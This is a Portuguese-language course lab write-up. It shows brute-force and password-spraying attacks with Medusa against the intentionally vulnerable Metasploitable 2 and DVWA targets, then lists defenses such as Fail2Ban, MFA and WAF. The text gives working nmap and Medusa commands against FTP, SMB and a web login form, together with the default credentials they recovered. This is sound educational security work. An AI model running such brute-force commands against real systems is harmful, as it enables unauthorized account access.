# Entrega-do-Desafio
Entrega do desafio DIO

Laboratório Prático: Ataques de Força Bruta com Medusa e Medidas de Mitigação

Aviso Ético e Legal: Este projeto foi desenvolvido exclusivamente para fins educacionais em um ambiente de laboratório isolado e controlado. Nunca utilize estas técnicas ou ferramentas contra sistemas ou redes sem autorização explícita por escrito.

Sobre o Projeto
Este repositório documenta a implementação prática de cenários de ataque de força bruta (Brute Force) e Password Spraying utilizando o Kali Linux e a ferramenta Medusa, tendo como alvos ambientes intencionalmente vulneráveis (Metasploitable 2 e DVWA). Além da exploração, o projeto aborda as principais contramedidas defensivas (Blue Team) para mitigar essas vulnerabilidades.

Arquitetura do Ambiente
O laboratório foi configurado em uma rede virtual isolada (Rede Interna) para garantir que nenhum tráfego malicioso vaze para a rede externa.
Máquina Virtual, Função, Sistema / Aplicação, Endereço IP (192.168.0.106)
Atacante, Auditoria e Exploração, Kali Linux  192.168.0.113
Alvo 1 Serviços de Rede (FTP, SMB), Metasploitable 2, 192.168.56.106
Alvo 2 Aplicação Web, DVWA (Damn Vulnerable Web App) 192.168.56.106
Ferramentas Utilizadas
VirtualBox: Virtualização do ambiente.
Nmap: Reconhecimento de rede e enumeração de serviços.
Medusa: Ferramenta modular e paralela para ataques de força bruta em protocolos de rede e formulários web.


Passo a Passo da Execução

1. Reconhecimento e Enumeração
Antes de iniciar os ataques, foi realizada uma varredura com o `nmap` para identificar portas abertas e versões dos serviços ativos no alvo:
nmap -sV -p 21,22,80,139,445 192.168.0.106

2. Preparação das Wordlists
Para otimizar os testes em laboratório, foram criadas duas listas personalizadas:
usuarios.txt: Contendo usuários comuns e padrão (admin, msfadmin, user, root, guest).
senhas.txt: Contendo senhas fracas e padrão (123456, password, msfadmin, admin123, toor).

3. Cenários de Ataque com Medusa
Cenário A: Força Bruta no Serviço FTP (Metasploitable 2)
Exploração da porta 21 (vsftpd) testando combinações de usuários e senhas:
medusa -h 192.168.0.106 -U usuarios.txt -P senhas.txt -M ftp
Resultado obtido: Credencial válida encontrada (msfadmin:msfadmin).
Cenário B: Password Spraying em SMB (Metasploitable 2)
Técnica utilizada para testar uma única senha comum contra múltiplos usuários, reduzindo a chance de bloqueio de contas:
medusa -h 192.168.0.106 -U usuarios.txt -p msfadmin -M smbnt
Resultado obtido: Acesso validado no serviço Samba.
Cenário C: Força Bruta em Formulário Web (DVWA)
Com o DVWA configurado no nível de segurança Low, o módulo web-form foi utilizado para automatizar tentativas de login via método POST:
medusa -h 192.168.0.106 -U usuarios.txt -P senhas.txt -M http \ -m PAGE:"dvwa/login.php" \ -m FORM-DATA:"username=^USER^&password=^PASS^&Login=Login" \ -m "FAIL=Login failed" -t 6
Resultado obtido: Credencial administrativa descoberta (admin:password).
Medidas de Prevenção e Mitigação (Defesa)
Para proteger ambientes reais contra os ataques simulados acima, recomenda-se a aplicação das seguintes camadas de segurança:
1. Bloqueio Automatizado (Rate Limiting & Fail2Ban): Configurar o Fail2Ban nos servidores Linux para monitorar logs de autenticação e bloquear temporariamente endereços IP após múltiplas falhas consecutivas.
2. Autenticação Multifator (MFA): Implementar MFA em serviços críticos (VPN, SSH, painéis administrativos) para que a posse da senha não seja suficiente para o acesso.
3. Política de Senhas Fortes: Exigir senhas complexas (mínimo de 12 caracteres, misturando letras maiúsculas, minúsculas, números e símbolos) e bloquear senhas presentes em listas de vazamentos conhecidos.
4. Hardening de Serviços e Protocolos:
Substituir protocolos sem criptografia (FTP, Telnet) por SFTP e SSH.
Desabilitar login direto como `root` e priorizar autenticação via chaves SSH em vez de senhas.
Restringir acesso anônimo e aplicar assinatura de pacotes no protocolo SMB.

5. Proteção em Aplicações Web (WAF e CAPTCHA): Implementar desafios CAPTCHA após tentativas falhas de login e utilizar um Web Application Firewall (WAF) para mitigar requisições automatizadas.
Autor
Desenvolvido por [Carlos Bezerra da Silva Neto].
